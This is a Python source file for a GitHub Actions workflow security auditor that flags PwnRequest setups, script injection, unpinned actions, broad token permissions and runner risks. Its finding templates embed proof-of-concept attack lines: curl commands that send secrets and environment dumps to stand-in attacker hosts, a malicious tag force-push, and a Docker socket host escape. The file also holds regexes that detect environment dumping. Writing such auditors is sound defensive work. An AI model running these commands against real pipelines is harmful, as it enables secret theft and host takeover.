"""
NetSpecter CI/CD Workflow Security Auditor.
Performs deep static AST and semantic analysis of GitHub Actions and GitLab CI workflows
to uncover PwnRequest vectors, expression command injections, unpinned third-party actions,
overprivileged tokens, and self-hosted runner breakout risks.
"""

from __future__ import annotations

import logging
import re
from pathlib import Path
from typing import Any

import yaml

from netspecter.core.models import RiskSeverity
from netspecter.supplychain.models import (
    SupplyChainFinding,
    SupplyChainFindingType,
    WorkflowAnalysis,
)

logger = logging.getLogger("netspecter.supplychain.workflow_auditor")

# Known untrusted GitHub Actions expression contexts that allow attacker control
UNTRUSTED_GITHUB_EXPRESSIONS = [
    r"github\.event\.issue\.title",
    r"github\.event\.issue\.body",
    r"github\.event\.pull_request\.title",
    r"github\.event\.pull_request\.body",
    r"github\.event\.comment\.body",
    r"github\.event\.review\.body",
    r"github\.event\.pages.*\.page_name",
    r"github\.event\.commits.*\.message",
    r"github\.event\.head_commit\.message",
    r"github\.head_ref",
    r"github\.event\.client_payload",
    r"github\.event\.inputs",
]

COMMIT_SHA_PATTERN = re.compile(r"^[0-9a-f]{40}$", re.IGNORECASE)


class WorkflowAuditor:
    """Enterprise-grade CI/CD workflow security auditor."""

    @classmethod
    def audit_file(cls, file_path: str | Path) -> WorkflowAnalysis:
        """Audit a single GitHub Actions workflow YAML file on disk."""
        path = Path(file_path)
        if not path.is_file():
            raise FileNotFoundError(f"Workflow file not found: {path}")

        try:
            content = path.read_text(encoding="utf-8")
        except Exception as exc:
            logger.error("Failed to read workflow %s: %s", path, exc)
            return WorkflowAnalysis(
                file_path=str(path),
                workflow_name=path.name,
                findings=[],
            )

        return cls.audit_content(content, filename=str(path))

    @classmethod
    def audit_content(
        cls, content: str, filename: str = ".github/workflows/ci.yml"
    ) -> WorkflowAnalysis:
        """Audit workflow string content and return detailed analysis and findings."""
        findings: list[SupplyChainFinding] = []
        parsed_yaml: dict[str, Any] = {}

        # 1. Parse YAML with safe loader
        try:
            parsed = yaml.safe_load(content)
            if isinstance(parsed, dict):
                parsed_yaml = parsed
        except Exception as exc:
            logger.debug(
                "Standard YAML parsing failed for %s (likely templated expressions): %s",
                filename,
                exc,
            )

        workflow_name = str(parsed_yaml.get("name") or Path(filename).stem)
        triggers = cls._extract_triggers(parsed_yaml, content)
        jobs = parsed_yaml.get("jobs", {}) if isinstance(parsed_yaml.get("jobs"), dict) else {}
        jobs_count = len(jobs)

        # 2. Check for PwnRequest (pull_request_target with untrusted head checkout)
        pwn_request_found = cls._check_pwn_request(triggers, jobs, content, filename, findings)

        # 3. Check for Inline Script / Expression Injections
        script_injection_found = cls._check_script_injections(jobs, content, filename, findings)

        # 4. Check for Unpinned Third-Party Actions (Mutable Tags)
        unpinned_count = cls._check_unpinned_actions(jobs, content, filename, findings)

        # 5. Check for Overprivileged GITHUB_TOKEN and Insecure Permissions
        cls._check_permissions(parsed_yaml, jobs, triggers, filename, findings)

        # 6. Check for Self-Hosted Runner and Docker Socket Exposure
        is_self_hosted = cls._check_runner_security(jobs, content, filename, findings)

        # 7. Check for Environment and Secret Dump Vulnerabilities
        cls._check_secrets_exposure(jobs, content, filename, findings)

        # 8. Check for OIDC Usage
        has_oidc = cls._check_oidc_presence(content, jobs)

        return WorkflowAnalysis(
            file_path=filename,
            workflow_name=workflow_name,
            triggers=triggers,
            jobs_count=jobs_count,
            has_pwn_request=pwn_request_found,
            has_script_injection=script_injection_found,
            unpinned_actions_count=unpinned_count,
            has_oidc_usage=has_oidc,
            is_self_hosted=is_self_hosted,
            findings=findings,
        )

    @classmethod
    def _extract_triggers(cls, parsed: dict[Any, Any], raw_content: str) -> list[str]:
        """Extract event triggers defined in workflow."""
        on_block = parsed.get("on") or parsed.get(
            True
        )  # YAML parses unquoted 'on:' as boolean True
        triggers: list[str] = []

        if isinstance(on_block, str):
            triggers.append(on_block)
        elif isinstance(on_block, list):
            triggers.extend(str(t) for t in on_block)
        elif isinstance(on_block, dict):
            triggers.extend(str(k) for k in on_block.keys())
        else:
            # Fallback regex over raw text
            match = re.search(
                r"^\s*(?:on|true):\s*([a-zA-Z0-9_\-\[\]\,\s]+)", raw_content, re.MULTILINE
            )
            if match:
                raw_trig = match.group(1).replace("[", "").replace("]", "").split(",")
                triggers = [t.strip() for t in raw_trig if t.strip()]

        return triggers

    @classmethod
    def _check_pwn_request(
        cls,
        triggers: list[str],
        jobs: dict[str, Any],
        raw_content: str,
        filename: str,
        findings: list[SupplyChainFinding],
    ) -> bool:
        """
        Detects PwnRequest pattern:
        Workflow triggers on 'pull_request_target' (which runs in context of base repo with secrets)
        AND checks out the untrusted head commit of the PR.
        """
        is_pr_target = (
            any(t == "pull_request_target" for t in triggers)
            or "pull_request_target:" in raw_content
        )
        if not is_pr_target:
            return False

        has_untrusted_checkout = False
        untrusted_ref = ""
        line_num: int | None = None

        # Check in parsed jobs
        for _job_name, job_data in jobs.items():
            if not isinstance(job_data, dict):
                continue
            steps = job_data.get("steps", [])
            if not isinstance(steps, list):
                continue
            for step in steps:
                if not isinstance(step, dict):
                    continue
                uses = str(step.get("uses", "")).lower()
                with_params = step.get("with", {})
                if "actions/checkout" in uses and isinstance(with_params, dict):
                    ref = str(with_params.get("ref", ""))
                    if any(
                        expr in ref.lower()
                        for expr in [
                            "github.event.pull_request.head.sha",
                            "github.head_ref",
                            "github.event.pull_request.head.ref",
                        ]
                    ):
                        has_untrusted_checkout = True
                        untrusted_ref = ref
                        break

        # Regex fallback on raw content
        if not has_untrusted_checkout:
            checkout_match = re.search(
                r"uses:\s*actions/checkout@[^\n]+\n(?:[ \t]+[^\n]+\n)*?[ \t]+ref:\s*(\$\{\{\s*github\.(?:event\.pull_request\.head\.sha|head_ref)\s*\}\})",
                raw_content,
                re.IGNORECASE,
            )
            if checkout_match:
                has_untrusted_checkout = True
                untrusted_ref = checkout_match.group(1)

        if has_untrusted_checkout:
            for idx, line in enumerate(raw_content.splitlines(), start=1):
                if "pull_request_target" in line:
                    line_num = idx
                    break

            findings.append(
                SupplyChainFinding(
                    vuln_type=SupplyChainFindingType.PWN_REQUEST,
                    title="PwnRequest: Untrusted Code Checkout via pull_request_target",
                    severity=RiskSeverity.CRITICAL,
                    file_path=filename,
                    line_number=line_num,
                    cwe_id="CWE-829",
                    mitre_attack="MITRE ATT&CK T1195.002: Compromise Software Supply Chain",
                    target_component=f"Workflow trigger pull_request_target + actions/checkout with ref: {untrusted_ref}",
                    description=(
                        "Workflow triggers on 'pull_request_target' (which possesses repository secrets and write tokens) "
                        f"while checking out untrusted PR head commit '{untrusted_ref}'. Malicious pull requests submitted from "
                        "forks execute arbitrary build commands, exfiltrating repository secrets and GITHUB_TOKEN."
                    ),
                    proof_of_concept=(
                        "# Attacker submits PR from fork containing modified Makefile or package.json build script:\n"
                        'curl -X POST -d "$SECRET_KEY" https://attacker-c2.net/steal\n'
                    ),
                    remediation=(
                        "Replace 'pull_request_target' with standard 'pull_request', or checkout the base repository and "
                        "process PR metadata without checking out or executing untrusted code."
                    ),
                )
            )
            return True

        return False

    @classmethod
    def _check_script_injections(
        cls,
        jobs: dict[str, Any],
        raw_content: str,
        filename: str,
        findings: list[SupplyChainFinding],
    ) -> bool:
        """
        Detects direct interpolation of untrusted GitHub expressions into shell 'run:' commands.
        e.g., run: echo "Title: ${{ github.event.issue.title }}"
        """
        injections_found = False
        lines = raw_content.splitlines()

        for idx, line in enumerate(lines, start=1):
            for untrusted in UNTRUSTED_GITHUB_EXPRESSIONS:
                pattern = rf"\$\{{\{{\s*{untrusted}.*?\}}\}}"
                if re.search(pattern, line):
                    # Check if line is within or near a 'run:' step
                    window = "\n".join(lines[max(0, idx - 5) : min(len(lines), idx + 2)])
                    if "run:" in window:
                        injections_found = True
                        matched_expr = re.search(pattern, line).group(0)  # type: ignore
                        findings.append(
                            SupplyChainFinding(
                                vuln_type=SupplyChainFindingType.SCRIPT_INJECTION,
                                title="Expression / Script Injection in Inline Shell Command",
                                severity=RiskSeverity.HIGH,
                                file_path=filename,
                                line_number=idx,
                                cwe_id="CWE-78",
                                mitre_attack="MITRE ATT&CK T1059.004: Command and Scripting Interpreter - Unix Shell",
                                target_component=f"Step run command containing: {matched_expr}",
                                description=(
                                    f"Direct interpolation of untrusted context '{matched_expr}' detected in shell execution block. "
                                    "An attacker can craft an issue, pull request title, or commit message containing command delimiters "
                                    "(e.g., ';', '$(...)', '`...`') to achieve Remote Code Execution (RCE) inside the runner."
                                ),
                                proof_of_concept=(
                                    "# Craft issue title containing command breakout:\n"
                                    'title: "Security Bug \\"; env | curl -X POST --data-binary @- http://attacker.corp/exfil; echo \\""'
                                ),
                                remediation=(
                                    "Pass untrusted context values through intermediate environment variables rather than inline interpolation:\n"
                                    "  env:\n"
                                    f"    SAFE_INPUT: {matched_expr}\n"
                                    '  run: echo "Title: $SAFE_INPUT"'
                                ),
                            )
                        )
                        break

        return injections_found

    @classmethod
    def _check_unpinned_actions(
        cls,
        jobs: dict[str, Any],
        raw_content: str,
        filename: str,
        findings: list[SupplyChainFinding],
    ) -> int:
        """
        Detects third-party actions referenced by mutable tags (e.g., @v1, @main)
        instead of immutable 40-character commit SHAs.
        """
        unpinned_count = 0
        lines = raw_content.splitlines()

        action_regex = re.compile(r"uses:\s*([a-zA-Z0-9_\-\.]+/[a-zA-Z0-9_\-\.]+)@([^\s#]+)")
        for idx, line in enumerate(lines, start=1):
            match = action_regex.search(line)
            if match:
                action_name = match.group(1)
                action_ref = match.group(2)

                # Ignore local repo actions (e.g. ./.github/actions/local)
                if action_name.startswith("."):
                    continue

                if not COMMIT_SHA_PATTERN.match(action_ref):
                    unpinned_count += 1
                    findings.append(
                        SupplyChainFinding(
                            vuln_type=SupplyChainFindingType.UNPINNED_ACTION,
                            title=f"Unpinned Third-Party Action: {action_name}@{action_ref}",
                            severity=RiskSeverity.MEDIUM,
                            file_path=filename,
                            line_number=idx,
                            cwe_id="CWE-829",
                            mitre_attack="MITRE ATT&CK T1195.001: Compromise Software Dependencies",
                            target_component=f"uses: {action_name}@{action_ref}",
                            description=(
                                f"Action '{action_name}' is referenced with mutable tag '@{action_ref}'. "
                                "If the upstream developer account or repository is compromised, malicious code can be pushed "
                                "to this tag, compromising your build pipeline without any change in your repository."
                            ),
                            proof_of_concept=(
                                f"# Upstream tag force-push scenario:\n"
                                f"git tag -d {action_ref} && git tag {action_ref} <malicious-commit-sha> && git push --tags"
                            ),
                            remediation=(
                                f"Pin the action to its full 40-character commit SHA with tag comment:\n"
                                f"  uses: {action_name}@<full_commit_sha> # {action_ref}"
                            ),
                        )
                    )

        return unpinned_count

    @classmethod
    def _check_permissions(
        cls,
        parsed: dict[str, Any],
        jobs: dict[str, Any],
        triggers: list[str],
        filename: str,
        findings: list[SupplyChainFinding],
    ) -> None:
        """Check for excessive GITHUB_TOKEN permissions."""
        perms = parsed.get("permissions")
        if perms == "write-all":
            findings.append(
                SupplyChainFinding(
                    vuln_type=SupplyChainFindingType.POISONED_TOKEN,
                    title="Overprivileged GITHUB_TOKEN: Global write-all Permissions Granted",
                    severity=RiskSeverity.HIGH,
                    file_path=filename,
                    cwe_id="CWE-272",
                    mitre_attack="MITRE ATT&CK T1078: Valid Accounts",
                    target_component="permissions: write-all",
                    description=(
                        "Workflow grants broad 'write-all' permissions across contents, packages, issues, and security events. "
                        "Any compromised build step or dependency can modify git branches, release binaries, or access private assets."
                    ),
                    remediation=(
                        "Specify least-privilege permissions at top-level:\n"
                        "permissions:\n"
                        "  contents: read"
                    ),
                )
            )

        # Check job-level id-token: write combined with PR triggers
        for job_name, job_data in jobs.items():
            if isinstance(job_data, dict):
                job_perms = job_data.get("permissions")
                if isinstance(job_perms, dict) and job_perms.get("id-token") == "write":
                    if any("pull_request" in t for t in triggers):
                        findings.append(
                            SupplyChainFinding(
                                vuln_type=SupplyChainFindingType.POISONED_TOKEN,
                                title=f"High Risk OIDC id-token: write on Pull Request in Job '{job_name}'",
                                severity=RiskSeverity.HIGH,
                                file_path=filename,
                                cwe_id="CWE-272",
                                mitre_attack="MITRE ATT&CK T1484: Domain Policy Modification",
                                target_component=f"Job '{job_name}' permissions.id-token: write",
                                description=(
                                    f"Job '{job_name}' grants 'id-token: write' while listening to pull request events. "
                                    "Untrusted PRs from external contributors may forge OIDC authentication tokens to assume cloud roles."
                                ),
                                remediation="Restrict 'id-token: write' exclusively to protected main branches and release workflows.",
                            )
                        )

    @classmethod
    def _check_runner_security(
        cls,
        jobs: dict[str, Any],
        raw_content: str,
        filename: str,
        findings: list[SupplyChainFinding],
    ) -> bool:
        """Check for self-hosted runner risks and Docker socket mounts."""
        is_self_hosted = False

        if "self-hosted" in raw_content.lower():
            is_self_hosted = True
            findings.append(
                SupplyChainFinding(
                    vuln_type=SupplyChainFindingType.RUNNER_BREAKOUT,
                    title="Self-Hosted Runner Persistence & Lateral Movement Risk",
                    severity=RiskSeverity.HIGH,
                    file_path=filename,
                    cwe_id="CWE-250",
                    mitre_attack="MITRE ATT&CK T1059: Command and Scripting Interpreter",
                    target_component="runs-on: [self-hosted, ...]",
                    description=(
                        "Workflow executes on a self-hosted runner. Without strict ephemeral virtualization, any malicious "
                        "PR or dependency execution leaves persistent malware or backdoors in the internal runner host network."
                    ),
                    remediation="Use ephemeral GitHub-hosted runners or ephemeral Kubernetes Action Runners (ARC) with just-in-time sandboxing.",
                )
            )

        if "/var/run/docker.sock" in raw_content:
            findings.append(
                SupplyChainFinding(
                    vuln_type=SupplyChainFindingType.RUNNER_BREAKOUT,
                    title="Dangerous Docker Socket Mount (/var/run/docker.sock) Leading to Host Takeover",
                    severity=RiskSeverity.CRITICAL,
                    file_path=filename,
                    cwe_id="CWE-250",
                    mitre_attack="MITRE ATT&CK T1611: Escape to Host",
                    target_component="volume mount: /var/run/docker.sock",
                    description=(
                        "Mounting the host Docker socket inside runner containers provides full root access to the parent host. "
                        "Attacker commands can spawn privileged containers mounting the host root filesystem ('/')."
                    ),
                    proof_of_concept="docker run -v /:/host -it alpine chroot /host",
                    remediation="Remove Docker socket mounting; adopt rootless Kaniko or Buildah for in-container container image builds.",
                )
            )

        return is_self_hosted

    @classmethod
    def _check_secrets_exposure(
        cls,
        jobs: dict[str, Any],
        raw_content: str,
        filename: str,
        findings: list[SupplyChainFinding],
    ) -> None:
        """Detect patterns that dump all environment variables or secrets into logs/files."""
        dangerous_dumps = [
            r"env\s*>\s*[a-zA-Z0-9_\-\.\/]+",
            r"printenv\s*>\s*[a-zA-Z0-9_\-\.\/]+",
            r"export\s*>\s*[a-zA-Z0-9_\-\.\/]+",
        ]
        lines = raw_content.splitlines()
        for idx, line in enumerate(lines, start=1):
            for d in dangerous_dumps:
                if re.search(d, line):
                    findings.append(
                        SupplyChainFinding(
                            vuln_type=SupplyChainFindingType.SECRETS_EXPOSURE,
                            title="Build Environment & Secrets Dumping to Disk / Artifacts",
                            severity=RiskSeverity.HIGH,
                            file_path=filename,
                            line_number=idx,
                            cwe_id="CWE-200",
                            mitre_attack="MITRE ATT&CK T1552: Unsecured Credentials",
                            target_component=f"Command: {line.strip()}",
                            description=(
                                f"Detected command dumping all environment variables: '{line.strip()}'. "
                                "If these files are archived as workflow artifacts or written to disk, sensitive secrets, "
                                "API keys, and GITHUB_TOKENs are exposed to all repository viewers."
                            ),
                            remediation="Avoid dumping full environment variables. Explicitly specify required non-secret parameters only.",
                        )
                    )
                    break

    @classmethod
    def _check_oidc_presence(cls, raw_content: str, jobs: dict[str, Any]) -> bool:
        """Detect whether OIDC cloud authentication actions are utilized in the workflow."""
        oidc_actions = [
            "aws-actions/configure-aws-credentials",
            "google-github-actions/auth",
            "azure/login",
        ]
        return any(act in raw_content for act in oidc_actions)
